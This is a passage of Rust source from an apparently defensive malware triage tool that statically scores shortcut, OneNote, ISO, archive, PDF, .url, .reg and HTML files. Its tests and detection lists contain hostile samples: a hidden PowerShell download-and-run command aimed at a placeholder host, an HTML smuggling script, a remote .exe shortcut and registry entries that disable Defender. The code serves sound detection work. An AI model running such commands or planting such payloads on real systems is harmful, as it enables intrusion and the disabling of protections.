            out.extend_from_slice(b"PK\x03\x04"); out.extend_from_slice(&[20,0,0,0,0,0,0,0,0,0]); out.extend_from_slice(&[0;4]); // crc
            out.extend_from_slice(&2u32.to_le_bytes()); out.extend_from_slice(&2u32.to_le_bytes());
            out.extend_from_slice(&(n.len() as u16).to_le_bytes()); out.extend_from_slice(&[0,0]); out.extend_from_slice(n.as_bytes()); out.extend_from_slice(b"hi");
            cd.extend_from_slice(b"PK\x01\x02"); cd.extend_from_slice(&[20,0,20,0,0,0,0,0,0,0,0,0]); cd.extend_from_slice(&[0;4]);
            cd.extend_from_slice(&2u32.to_le_bytes()); cd.extend_from_slice(&2u32.to_le_bytes());
            cd.extend_from_slice(&(n.len() as u16).to_le_bytes()); cd.extend_from_slice(&[0;12]); cd.extend_from_slice(&off.to_le_bytes()); cd.extend_from_slice(n.as_bytes());
        }
        let cdo = out.len() as u32; out.extend_from_slice(&cd);
        out.extend_from_slice(b"PK\x05\x06"); out.extend_from_slice(&[0,0,0,0]); out.extend_from_slice(&(names.len() as u16).to_le_bytes()); out.extend_from_slice(&(names.len() as u16).to_le_bytes());
        out.extend_from_slice(&(cd.len() as u32).to_le_bytes()); out.extend_from_slice(&cdo.to_le_bytes()); out.extend_from_slice(&[0,0]);
        out
    }
    #[test]
    fn plain_zip_flags_double_extension() {
        let t = super::triage(&stored_zip(&["invoice.pdf.exe", "readme.txt"]));
        assert!(t.contains("file type : ZIP archive"), "{t}");
        assert!(t.contains("double extension: invoice.pdf.exe"), "{t}");
        assert!(t.contains("HIGH"), "{t}");
        let c = super::triage(&stored_zip(&["a.txt", "b.png"]));
        assert!(c.contains("CLEAN-LOOKING"), "{c}");
    }
}

fn is_lnk(b: &[u8]) -> bool {
    b.len() > 76 && b[..4] == [0x4C, 0, 0, 0] && b[4..20] == [0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46]
}

/// Printable ASCII and UTF-16LE strings (min length 6) from a shortcut file, in order of appearance.
fn lnk_strings(b: &[u8]) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    for &c in b { if (0x20..0x7f).contains(&c) { cur.push(c as char); } else { if cur.len() >= 6 { out.push(std::mem::take(&mut cur)); } else { cur.clear(); } } }
    if cur.len() >= 6 { out.push(cur); }
    let mut cur = String::new();
    let mut i = 0;
    while i + 1 < b.len() {
        if b[i + 1] == 0 && (0x20..0x7f).contains(&b[i]) { cur.push(b[i] as char); i += 2; } else { if cur.len() >= 6 { out.push(std::mem::take(&mut cur)); } else { cur.clear(); } i += 1; }
    }
    if cur.len() >= 6 { out.push(cur); }
    out
}

/// Triage for Windows shortcut (.lnk) files: a common phishing and malware launcher. Static only: the shortcut is parsed as bytes, never opened.
fn lnk_triage(bytes: &[u8]) -> String {
    let mut o = header("Windows shortcut (.lnk)", bytes);
    let strs = lnk_strings(bytes);
    let hay = strs.join("\n").to_lowercase();
    let launchers = ["powershell", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "regsvr32", "certutil", "bitsadmin", "curl ", "msiexec", "forfiles", "conhost"];
    let hits: Vec<&str> = launchers.iter().copied().filter(|k| hay.contains(k)).collect();
    let urls: Vec<&String> = strs.iter().filter(|s| s.starts_with("http://") || s.starts_with("https://") || s.contains("http://") || s.contains("https://")).collect();
    let long_args = strs.iter().map(|s| s.len()).max().unwrap_or(0) > 260;
    let big = bytes.len() > 20_000;
    let hidden = hay.contains("-windowstyle hidden") || hay.contains("-w hidden") || hay.contains("-nop") || hay.contains("-enc");
    let mut score = 0u32;
    if !hits.is_empty() { score += 30; }
    if hidden { score += 25; }
    if !urls.is_empty() { score += 20; }
    if long_args { score += 15; }
    if big { score += 15; }
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {}/100, capability not proof)\n", score.min(100)));
    o.push_str("top reasons:\n");
    let mut n = 0;
    if !hits.is_empty() { o.push_str(&format!("  [high] launches a script/shell tool: {}\n", hits.join(", "))); n += 1; }
    if hidden { o.push_str("  [high] hidden window, no-profile or encoded-command flags\n"); n += 1; }
    for u in urls.iter().take(2) {
        let at = u.find("http://").or_else(|| u.find("https://")).unwrap_or(0);
        let url: String = u[at..].chars().take_while(|c| !c.is_whitespace() && *c != '"' && *c != '\'' && *c != ')').take(80).collect();
        o.push_str(&format!("  [warn] URL: {url}\n")); n += 1;
    }
    if long_args { o.push_str("  [warn] very long string (over 260 chars): long command lines hide payloads\n"); n += 1; }
    if big { o.push_str(&format!("  [warn] shortcut is {} bytes: normal ones are about 1-3 KB, a big one can carry an embedded payload\n", bytes.len())); n += 1; }
    if n == 0 { o.push_str("  none found\n"); }
    next_steps(&mut o, &["strings", "carve", "ioc", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod lnk_tests {
    fn lnk(extra: &[u8]) -> Vec<u8> {
        let mut b = vec![0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
        b.resize(76, 0); b.extend_from_slice(extra); b
    }
    #[test]
    fn lnk_with_powershell_is_flagged() {
        let mut arg = Vec::new();
        for c in "powershell -w hidden -nop -c iex(iwr http://x.example.invalid/a)".encode_utf16() { arg.extend_from_slice(&c.to_le_bytes()); }
        let t = super::triage(&lnk(&arg));
        assert!(t.contains("Windows shortcut"), "{t}");
        assert!(t.contains("launches a script/shell tool: powershell") && t.contains("HIGH"), "{t}");
        let c = super::triage(&lnk(b"C:\\Windows\\notepad.exe"));
        assert!(c.contains("CLEAN-LOOKING"), "{c}");
    }
}

const ONE_MAGIC: [u8; 16] = [0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96, 0xD3];
const ONE_FILE_GUID: [u8; 16] = [0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC];

fn is_onenote(b: &[u8]) -> bool { b.len() > 64 && b[..16] == ONE_MAGIC }

/// What an embedded OneNote file looks like from its first bytes.
fn embedded_kind(d: &[u8]) -> (&'static str, bool) {
    if d.starts_with(b"MZ") { return ("Windows executable (PE)", true); }
    if d.starts_with(b"PK\x03\x04") { return ("ZIP/Office/JAR archive", false); }
    if d.starts_with(b"{\\rtf") { return ("RTF document", false); }
    if d.starts_with(&[0x4C, 0, 0, 0, 0x01, 0x14, 0x02]) { return ("Windows shortcut (.lnk)", true); }
    let head: String = d.iter().take(400).filter(|c| **c >= 0x20 && **c < 0x7f || **c == b'\n').map(|c| *c as char).collect::<String>().to_lowercase();
    if head.contains("<hta:application") || head.contains("<script") { return ("HTA / script (HTML)", true); }
    if head.contains("wscript") || head.contains("createobject") || head.contains("powershell") || head.starts_with("@echo") || head.contains("cmd /c") { return ("script (VBS/JS/BAT/PS)", true); }
    if d.starts_with(b"\x89PNG") || d.starts_with(&[0xFF, 0xD8, 0xFF]) || d.starts_with(b"GIF8") { return ("image", false); }
    ("unknown data", false)
}

/// Triage for OneNote (.one) files, a malware delivery format: lists embedded files stored in the notebook. Static only: embedded files are only inspected by their first bytes, never extracted to disk or run.
fn onenote_triage(bytes: &[u8]) -> String {
    let mut o = header("OneNote notebook (.one)", bytes);
    let mut found: Vec<(usize, usize, &'static str, bool)> = Vec::new();
    let mut i = 0;
    while i + 36 <= bytes.len() {
        match bytes[i..].windows(16).position(|w| w == ONE_FILE_GUID) {
            None => break,
            Some(p) => {
                let at = i + p;
                if at + 36 > bytes.len() { break; }
                let len = u64::from_le_bytes(bytes[at + 16..at + 24].try_into().unwrap()) as usize;
                let data = &bytes[at + 36..(at + 36 + len.min(4096)).min(bytes.len())];
                let (k, risky) = embedded_kind(data);
                found.push((at + 36, len, k, risky));
                i = at + 36;
            }
        }
    }
    let strs = lnk_strings(bytes);
    let hay = strs.join("\n").to_lowercase();
    let launchers = ["powershell", "cmd.exe", "mshta", "wscript", "cscript", "rundll32", "regsvr32", "certutil", "bitsadmin"];
    let hits: Vec<&str> = launchers.iter().copied().filter(|k| hay.contains(k)).collect();
    let risky = found.iter().filter(|f| f.3).count();
    let mut score = 0u32;
    if risky > 0 { score += 60; }
    if !found.is_empty() { score += 15; }
    if !hits.is_empty() { score += 20; }
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {}/100, capability not proof)\n", score.min(100)));
    o.push_str(&format!("embedded  : {} file(s) stored in the notebook\n", found.len()));
    o.push_str("top reasons:\n");
    let mut n = 0;
    for f in found.iter().filter(|f| f.3).take(3) { o.push_str(&format!("  [high] embedded {} at offset {:#x}, {} bytes\n", f.2, f.0, f.1)); n += 1; }
    for f in found.iter().filter(|f| !f.3).take(2) { o.push_str(&format!("  [warn] embedded {} at offset {:#x}, {} bytes\n", f.2, f.0, f.1)); n += 1; }
    if !hits.is_empty() { o.push_str(&format!("  [warn] launcher names in the text: {}\n", hits.join(", "))); n += 1; }
    if n == 0 { o.push_str("  none found (no embedded files)\n"); }
    next_steps(&mut o, &["carve", "strings", "ioc", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod onenote_tests {
    fn one(files: &[&[u8]]) -> Vec<u8> {
        let mut b = super::ONE_MAGIC.to_vec(); b.resize(256, 0);
        for f in files {
            b.extend_from_slice(&super::ONE_FILE_GUID); b.extend_from_slice(&(f.len() as u64).to_le_bytes()); b.extend_from_slice(&[0u8; 12]); b.extend_from_slice(f); b.extend_from_slice(&[0u8; 16]);
        }
        b
    }
    #[test]
    fn onenote_embedded_pe_is_high() {
        let mut pe = b"MZ".to_vec(); pe.resize(200, 0);
        let t = super::triage(&one(&[&pe]));
        assert!(t.contains("OneNote notebook") && t.contains("1 file(s)"), "{t}");
        assert!(t.contains("[high] embedded Windows executable (PE)") && t.contains("HIGH"), "{t}");
        let c = super::triage(&one(&[]));
        assert!(c.contains("CLEAN-LOOKING"), "{c}");
    }
}

fn is_iso(b: &[u8]) -> bool { b.len() > 0x8800 && &b[0x8001..0x8006] == b"CD001" }

fn rd32(b: &[u8], o: usize) -> usize { b.get(o..o + 4).map(|x| u32::from_le_bytes([x[0], x[1], x[2], x[3]]) as usize).unwrap_or(0) }

/// Walk an ISO 9660 directory tree and return (path, size, hidden) for every file. Bounded: depth 5, 5000 entries.
fn iso_files(b: &[u8]) -> Vec<(String, usize, bool)> {
    let mut out = Vec::new();
    let mut stack: Vec<(usize, usize, String, u8)> = vec![(rd32(b, 0x8000 + 158), rd32(b, 0x8000 + 166), String::new(), 0)];
    while let Some((lba, size, prefix, depth)) = stack.pop() {
        let start = lba.saturating_mul(2048);
        let Some(dir) = b.get(start..start.saturating_add(size.min(1 << 20)).min(b.len())) else { continue };
        let mut p = 0;
        while p < dir.len() && out.len() < 5000 {
            let len = dir[p] as usize;
            if len == 0 { p = (p / 2048 + 1) * 2048; continue; }
            if p + len > dir.len() || len < 34 { break; }
            let flags = dir[p + 25];
            let nlen = dir[p + 32] as usize;
            if p + 33 + nlen > dir.len() { break; }
            let raw = &dir[p + 33..p + 33 + nlen];
            if !(raw == [0u8] || raw == [1u8]) {
                let mut name = String::from_utf8_lossy(raw).into_owned();
                if let Some(i) = name.find(';') { name.truncate(i); }
                let path = if prefix.is_empty() { name.clone() } else { format!("{prefix}/{name}") };
                if flags & 2 != 0 { if depth < 5 { stack.push((rd32(dir, p + 2), rd32(dir, p + 10), path, depth + 1)); } }
                else { out.push((path, rd32(dir, p + 10), flags & 1 != 0)); }
            }
            p += len;
        }
    }
    out
}

/// Triage for ISO disc images, a common way to deliver malware past mark-of-the-web. Lists the files only; nothing is mounted, extracted or run.
fn iso_triage(bytes: &[u8]) -> String {
    let mut o = header("ISO disc image", bytes);
    let files = iso_files(bytes);
    let risky = ["exe", "dll", "scr", "com", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "bat", "cmd", "lnk", "msi", "cpl", "jar"];
    let docs = ["pdf", "doc", "docx", "xls", "xlsx", "txt", "jpg", "png", "rtf"];
    let ext = |n: &str| n.rsplit('.').next().map(|e| e.to_ascii_lowercase()).unwrap_or_default();
    let rk: Vec<&(String, usize, bool)> = files.iter().filter(|f| risky.contains(&ext(&f.0).as_str())).collect();
    let dbl: Vec<&(String, usize, bool)> = files.iter().filter(|f| { let n = f.0.rsplit('/').next().unwrap_or(""); let parts: Vec<&str> = n.split('.').collect(); parts.len() >= 3 && docs.contains(&parts[parts.len() - 2].to_ascii_lowercase().as_str()) && risky.contains(&ext(n).as_str()) }).collect();
    let hidden = files.iter().filter(|f| f.2 && risky.contains(&ext(&f.0).as_str())).count();
    let label: String = bytes[0x8028..0x8048].iter().map(|c| if (0x20..0x7f).contains(c) { *c as char } else { ' ' }).collect::<String>().trim().to_string();
    let mut score = 0u32;
    if !rk.is_empty() { score += 30; }
    if !dbl.is_empty() { score += 40; }
    if hidden > 0 { score += 20; }
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("volume    : {}\n", if label.is_empty() { "(no label)" } else { &label }));
    o.push_str(&format!("files     : {} found in the disc image\n", files.len()));
    o.push_str(&format!("verdict   : {level} (heuristic score {}/100, capability not proof)\n", score.min(100)));
    o.push_str("top reasons:\n");
    let mut n = 0;
    for f in dbl.iter().take(3) { o.push_str(&format!("  [high] double extension: {}\n", f.0.chars().take(70).collect::<String>())); n += 1; }
    if !rk.is_empty() { o.push_str(&format!("  [warn] {} runnable or script file(s), e.g. {} ({} bytes)\n", rk.len(), rk[0].0.chars().take(50).collect::<String>(), rk[0].1)); n += 1; }
    if hidden > 0 { o.push_str(&format!("  [warn] {hidden} runnable file(s) marked hidden\n")); n += 1; }
    if n == 0 { o.push_str("  none found\n"); }
    next_steps(&mut o, &["strings", "carve", "ioc", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod iso_tests {
    fn iso(files: &[(&str, &[u8])]) -> Vec<u8> {
        fn both32(n: u32) -> Vec<u8> { let mut v = n.to_le_bytes().to_vec(); v.extend_from_slice(&n.to_be_bytes()); v }
        fn rec(name: &[u8], lba: u32, size: u32, flags: u8) -> Vec<u8> {
            let mut r = vec![0u8, 0]; r.extend(both32(lba)); r.extend(both32(size)); r.extend([0u8; 7]); r.push(flags); r.extend([0, 0, 1, 0, 0, 1]); r.push(name.len() as u8); r.extend_from_slice(name);
            if r.len() % 2 == 1 { r.push(0); } r[0] = r.len() as u8; r
        }
        let mut img = vec![0u8; 16 * 2048];
        let mut pvd = vec![0u8; 2048]; pvd[0] = 1; pvd[1..6].copy_from_slice(b"CD001"); pvd[6] = 1;
        pvd[40..48].copy_from_slice(b"TESTDISC");
        pvd[156..190].copy_from_slice(&rec(&[0], 18, 2048, 2)[..34]);
        let mut root = rec(&[0], 18, 2048, 2); root.extend(rec(&[1], 18, 2048, 2));
        let mut lba = 19u32; let mut data = Vec::new();
        for (n, d) in files { root.extend(rec(format!("{n};1").as_bytes(), lba, d.len() as u32, 0)); let secs = (d.len() + 2047) / 2048; let secs = secs.max(1); let mut x = d.to_vec(); x.resize(secs * 2048, 0); data.extend(x); lba += secs as u32; }
        root.resize(2048, 0);
        let mut term = vec![0u8; 2048]; term[0] = 255; term[1..6].copy_from_slice(b"CD001");
        img.extend(pvd); img.extend(term); img.extend(root); img.extend(data); img
    }
    #[test]
    fn iso_double_extension_is_high_and_clean_is_clean() {
        let t = super::triage(&iso(&[("INVOICE.PDF.EXE", b"MZ"), ("README.TXT", b"hi")]));
        assert!(t.contains("ISO disc image") && t.contains("2 found"), "{t}");
        assert!(t.contains("double extension: INVOICE.PDF.EXE") && t.contains("HIGH"), "{t}");
        let c = super::triage(&iso(&[("A.JPG", b"x"), ("B.TXT", b"y")]));
        assert!(c.contains("CLEAN-LOOKING"), "{c}");
    }
}

/// HTML smuggling: a page that builds a file in the browser (Blob/atob/msSaveBlob) and forces a download.
fn html_smuggling(low: &str) -> Option<crate::script_scan::Finding> {
    let builds = low.contains("new blob") || low.contains("createobjecturl") || low.contains("mssaveblob");
    let decodes = low.contains("atob(") || low.contains("fromcharcode") || low.contains("base64");
    let saves = low.contains("download=") || low.contains(".download") || low.contains("mssaveblob") || low.contains(".click()");
    let risky = [".exe", ".iso", ".img", ".zip", ".rar", ".7z", ".js", ".vbs", ".hta", ".lnk", ".msi", ".scr", ".dll", ".jar", ".bat", ".cmd", ".ps1"];
    let names_risky = low.match_indices("download").any(|(i, _)| { let end = (i + 120).min(low.len()); let w = low.get(i..end).unwrap_or(""); let w = w.split(';').next().unwrap_or(w); risky.iter().any(|e| w.contains(&format!("{e}\"")) || w.contains(&format!("{e}'"))) });
    if builds && decodes && saves && names_risky {
        Some(crate::script_scan::Finding { kind: "HTML smuggling".into(), severity: "high".into(), layer: 0, value: "builds a file in the browser from encoded data and forces a download".into(), note: "typical way to hide an EXE/ISO/ZIP inside a web page".into() })
    } else { None }
}

#[cfg(test)]
mod html_tests {
    use super::*;
    #[test]
    fn smuggling_detected_and_plain_page_is_clean() {
        let bad = "<script>var b=atob('TVq');var x=new blob([b]);a.href=url.createobjecturl(x);a.download='i.exe';a.click();</script>";
        assert!(html_smuggling(bad).is_some());
        assert!(html_smuggling("<html><p>hello</p><script>console.log(1)</script></html>").is_none());
    }
}

/// .url shortcut checks: remote file targets, UNC/WebDAV icon paths and runnable targets.
fn url_shortcut(low: &str) -> Vec<crate::script_scan::Finding> {
    let mk = |k: &str, sv: &str, v: &str, n: &str| crate::script_scan::Finding { kind: k.into(), severity: sv.into(), layer: 0, value: v.chars().take(80).collect(), note: n.into() };
    let mut out = Vec::new();
    let risky = [".exe", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".lnk", ".dll", ".msi", ".jar"];
    for l in low.lines() {
        let l = l.trim();
        if let Some(u) = l.strip_prefix("url=") {
            if u.starts_with("file:") || u.starts_with("\\\\") { out.push(mk("remote file target", "high", u, "shortcut opens a file from a network share, a known malware delivery trick")); }
            if risky.iter().any(|e| u.split(['?', '#']).next().unwrap_or(u).ends_with(e)) { out.push(mk("runnable target", "high", u, "shortcut points at a program or script")); }
        }
        if let Some(i) = l.strip_prefix("iconfile=") {
            if i.starts_with("\\\\") || i.starts_with("http") { out.push(mk("remote icon path", "warn", i, "icon is fetched from a remote host, which can leak credentials")); }
        }
    }
    out
}

#[cfg(test)]
mod url_tests {
    use super::*;
    #[test]
    fn url_shortcut_flags_remote_exe_and_plain_is_quiet() {
        assert_eq!(url_shortcut("[internetshortcut]\nurl=file://evil/x/p.exe\n").len(), 2);
        assert!(url_shortcut("[internetshortcut]\nurl=https://example.com/\n").is_empty());
    }
}

/// .reg checks: Defender switched off, debugger hijack, autorun that starts from a user-writable folder.
fn reg_checks(low: &str) -> Vec<crate::script_scan::Finding> {
    let mk = |k: &str, sv: &str, v: &str, n: &str| crate::script_scan::Finding { kind: k.into(), severity: sv.into(), layer: 0, value: v.chars().take(80).collect(), note: n.into() };
    let mut out = Vec::new();
    let mut in_run = false;
    for l in low.lines() {
        let l = l.trim().replace("\\\\", "\\"); let l = l.as_str();
        if l.starts_with('[') { in_run = l.contains("\\run]") || l.contains("\\runonce]"); if l.contains("image file execution options") { out.push(mk("debugger hijack key", "high", l, "Image File Execution Options can redirect a program to another one")); } }
        if l.contains("disableantispyware\"=dword:00000001") || l.contains("disablerealtimemonitoring\"=dword:00000001") { out.push(mk("Defender switched off", "high", l, "turns off Windows Defender protection")); }
        if in_run && (l.contains("\\users\\public") || l.contains("\\appdata\\") || l.contains("\\temp\\") || l.contains("%temp%") || l.contains("%appdata%")) { out.push(mk("autorun from user folder", "high", l, "starts a program from a user-writable folder at logon")); }
    }
    out
}

#[cfg(test)]
mod reg_tests {
    use super::*;
    #[test]
    fn reg_checks_flag_autorun_and_defender() {
        let bad = "[hkey_current_user\\software\\microsoft\\windows\\currentversion\\run]\n\"x\"=\"c:\\\\users\\public\\a.exe\"\n[hkey_local_machine\\software\\policies\\microsoft\\windows defender]\n\"disableantispyware\"=dword:00000001\n";
        assert_eq!(reg_checks(bad).len(), 2);
        assert!(reg_checks("[hkey_current_user\\software\\app]\n\"a\"=dword:00000001\n").is_empty());
    }
}

#[cfg(test)]
mod label_tests {
    use super::*;
    fn kind(b: &[u8]) -> String { triage(b).lines().find(|l| l.starts_with("file type")).unwrap_or("").to_string() }
    #[test]
    fn script_types_get_their_own_labels() {
        assert!(kind(b"<job><script language=\"JScript\">var a=1;</script></job>").contains("(.wsf)"));
        assert!(kind(b"<?XML version=\"1.0\"?><scriptlet><registration progid=\"x\"></registration></scriptlet>").contains("(.sct)"));
        assert!(kind(b"WEB\r\n1\r\nhttp://example.com/q\r\n").contains("(.iqy)"));
        assert!(kind(b"@echo off\r\necho hi\r\n").contains("batch file"));
        assert!(kind(b"<html><body>hi</body></html>").contains("HTML page"));
        assert!(kind(b"[InternetShortcut]\r\nURL=https://example.com/\r\n").contains("Internet shortcut"));
        assert!(kind(b"{\\rtf1\\ansi hello\\par}").contains("RTF document"));
    }
}

/// RAR / 7z / CAB / gzip / bzip2 / xz containers: named by magic. Contents are not unpacked; names that are stored in clear are scanned.
fn archive_kind(b: &[u8]) -> Option<&'static str> {
    if b.starts_with(b"Rar!\x1a\x07") { Some("RAR archive") }
    else if b.starts_with(b"7z\xbc\xaf\x27\x1c") { Some("7-Zip archive") }
    else if b.starts_with(b"MSCF\0\0\0\0") { Some("CAB archive") }
    else if b.starts_with(&[0x1f, 0x8b, 0x08]) { Some("gzip archive") }
    else if b.starts_with(b"BZh") && b.len() > 10 && (b'1'..=b'9').contains(&b[3]) && b[4..10] == [0x31, 0x41, 0x59, 0x26, 0x53, 0x59] { Some("bzip2 archive") }
    else if b.starts_with(&[0xfd, b'7', b'z', b'X', b'Z', 0]) { Some("xz archive") }
    else { None }
}

fn archive_triage(bytes: &[u8]) -> Option<String> {
    let kind = archive_kind(bytes)?;
    let risky = [".exe", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".lnk", ".dll", ".msi", ".jar", ".iso", ".img"];
    let mut names: Vec<String> = Vec::new();
    let mut cur = String::new();
    for &c in bytes.iter().take(4 << 20).chain(std::iter::once(&0u8)) {
        if (0x20..0x7f).contains(&c) { cur.push(c as char); } else {
            if cur.len() >= 5 { let l = cur.to_lowercase(); if risky.iter().any(|e| l.ends_with(e)) && !names.contains(&cur) { names.push(cur.clone()); } }
            cur.clear();
        }
    }
    let dbl = |n: &str| { let l = n.to_lowercase(); let parts: Vec<&str> = l.rsplit(['/', '\\']).next().unwrap_or(&l).split('.').collect(); parts.len() >= 3 && ["pdf", "doc", "docx", "xls", "xlsx", "jpg", "png", "txt"].contains(&parts[parts.len() - 2]) };
    let mut o = header(kind, bytes);
    let mut score = 0; let mut why: Vec<String> = Vec::new();
    for n in &names { if dbl(n) { score += 40; why.push(format!("  [high] double extension: {}", n.chars().take(80).collect::<String>())); } }
    if !names.is_empty() { score += 15; why.push(format!("  [warn] {} runnable or script name(s) stored in clear, e.g. {}", names.len(), names[0].chars().take(60).collect::<String>())); }
    let score = score.min(100);
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "UNKNOWN (contents not listed)" };
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str("note      : the archive is not unpacked; only names stored in clear are scanned\ntop reasons:\n");
    if why.is_empty() { o.push_str("  none found\n"); }
    for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
    next_steps(&mut o, &["strings", "carve", "entropy", "rules", "yara-export"]);
    Some(o)
}

#[cfg(test)]
mod archive_tests {
    use super::*;
    #[test]
    fn archives_are_named_and_double_extension_flagged() {
        let mut rar = b"Rar!\x1a\x07\x01\x00".to_vec(); rar.extend_from_slice(b"\0\0invoice.pdf.exe\0\0");
        let t = triage(&rar);
        assert!(t.contains("RAR archive") && t.contains("double extension"));
        let mut gz = vec![0x1f, 0x8b, 0x08, 0x00]; gz.extend_from_slice(&[1, 2, 3, 4, 5, 6, 7, 8]);
        let t = triage(&gz);
        assert!(t.contains("gzip archive") && t.contains("UNKNOWN"));
    }
}

fn count_key(b: &[u8], key: &[u8]) -> usize {
    if key.is_empty() || b.len() < key.len() { return 0; }
    let mut n = 0;
    for i in 0..=b.len() - key.len() {
        if &b[i..i + key.len()] == key {
            // whole name only: next byte must not continue the name
            let nx = b.get(i + key.len()).copied().unwrap_or(b' ');
            if !(nx.is_ascii_alphanumeric() || nx == b'#') { n += 1; }
        }
    }
    n
}

/// PDF keyword triage in the style of pdfid: counts risky name objects, nothing is rendered or run.
fn find_sub(h: &[u8], n: &[u8], from: usize) -> Option<usize> { if from >= h.len() { return None; } h[from..].windows(n.len()).position(|w| w == n).map(|p| p + from) }

/// Inflate FlateDecode streams (object streams hide keywords here). Capped: 300 streams, 4 MB each, 32 MB total.
fn pdf_inflated(b: &[u8]) -> (Vec<u8>, usize) {
    let mut out = Vec::new(); let mut n = 0; let mut pos = 0;
    while n < 300 && out.len() < (32 << 20) {
        let Some(s) = find_sub(b, b"stream", pos) else { break };
        pos = s + 6;
        if s >= 3 && &b[s - 3..s] == b"end" { continue; }
        let Some(e) = find_sub(b, b"endstream", pos) else { break };
        let mut st = pos; if b.get(st) == Some(&b'\r') { st += 1; } if b.get(st) == Some(&b'\n') { st += 1; }
        let dict = &b[s.saturating_sub(300)..s];
        if find_sub(dict, b"/FlateDecode", 0).is_some() || find_sub(dict, b"/Fl", 0).is_some() {
            if let Ok(d) = miniz_oxide::inflate::decompress_to_vec_zlib_with_limit(&b[st..e], 4 << 20) { out.extend_from_slice(&d); out.push(b'\n'); n += 1; }
        }
        pos = e + 9;
    }
    (out, n)
}

fn pdf_triage(raw: &[u8]) -> String {
    let (inf, nstreams) = pdf_inflated(raw);
    let mut joined = raw.to_vec(); joined.extend_from_slice(&inf);
    let bytes: &[u8] = &joined;
    let c = |k: &str| count_key(bytes, k.as_bytes());
    let (js, jsl, oa, aa, launch, emb, uri, rich, xfa, enc, obj) = (c("/JS"), c("/JavaScript"), c("/OpenAction"), c("/AA"), c("/Launch"), c("/EmbeddedFile"), c("/URI"), c("/RichMedia"), c("/XFA"), c("/Encrypt"), c("/ObjStm"));
    let hexnames = hidden_pdf_keywords(bytes);
    let mut score = 0u32; let mut why: Vec<String> = Vec::new();
    if launch > 0 { score += 45; why.push(format!("  [high] /Launch action x{launch}: can start a program")); }
    if (js + jsl) > 0 && (oa + aa) > 0 { score += 35; why.push(format!("  [high] JavaScript that runs on open (/JS x{} + /OpenAction x{})", js + jsl, oa + aa)); }
    else if (js + jsl) > 0 { score += 15; why.push(format!("  [warn] JavaScript present (/JS x{})", js + jsl)); }
    if emb > 0 { score += 15; why.push(format!("  [warn] embedded file(s): /EmbeddedFile x{emb}")); }
    if rich > 0 || xfa > 0 { score += 10; why.push(format!("  [warn] RichMedia/XFA content (RichMedia x{rich}, XFA x{xfa})")); }
    if hexnames > 0 { score += 15; why.push(format!("  [warn] risky keyword(s) hidden with #hex escapes x{hexnames} (e.g. /J#61vaScript)")); }
    if enc > 0 { why.push("  [info] /Encrypt present: some content may be hidden".to_string()); }
    let score = score.min(100);
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    let mut o = header("PDF document", raw);
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str(&format!("streams   : {nstreams} compressed stream(s) inflated in memory and scanned too\n"));
    o.push_str(&format!("keywords  : objects {obj} ObjStm, JS {}, OpenAction {}, AA {aa}, Launch {launch}, EmbeddedFile {emb}, URI {uri}\n", js + jsl, oa));
    o.push_str("top reasons:\n");
    if why.is_empty() { o.push_str("  none found\n"); }
    for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
    next_steps(&mut o, &["strings", "carve", "ioc", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod pdf_tests {
    use super::*;
    #[test]
    fn pdf_launch_and_js_are_flagged_and_plain_is_clean() {
        let bad = b"%PDF-1.7\n1 0 obj<</OpenAction<</S/JavaScript/JS(x)>>>>endobj\n2 0 obj<</S/Launch/F(cmd.exe)>>endobj";
        let t = triage(bad);
        assert!(t.contains("HIGH") && t.contains("/Launch"));
        assert!(triage(b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\n%%EOF").contains("CLEAN-LOOKING"));
        let z = miniz_oxide::deflate::compress_to_vec_zlib(b"<</S/Launch/F(cmd.exe)>>", 6);
        let mut p = b"%PDF-1.5\n4 0 obj<</Type/ObjStm/Filter/FlateDecode>>\nstream\n".to_vec(); p.extend_from_slice(&z); p.extend_from_slice(b"\nendstream\nendobj\n");
        let t = triage(&p);
        assert!(t.contains("/Launch") && t.contains("1 compressed"));
    }
}

/// Count names that only turn into a risky keyword after #hex decoding. Ordinary escapes (font names with #20) do not count.
fn hidden_pdf_keywords(b: &[u8]) -> usize {
    let risky = ["js", "javascript", "launch", "openaction", "aa", "embeddedfile", "richmedia", "xfa", "submitform", "importdata"];
    let mut n = 0; let mut i = 0;
    while i < b.len() {
        if b[i] == b'/' {
            let mut j = i + 1; let mut name = String::new(); let mut esc = false;
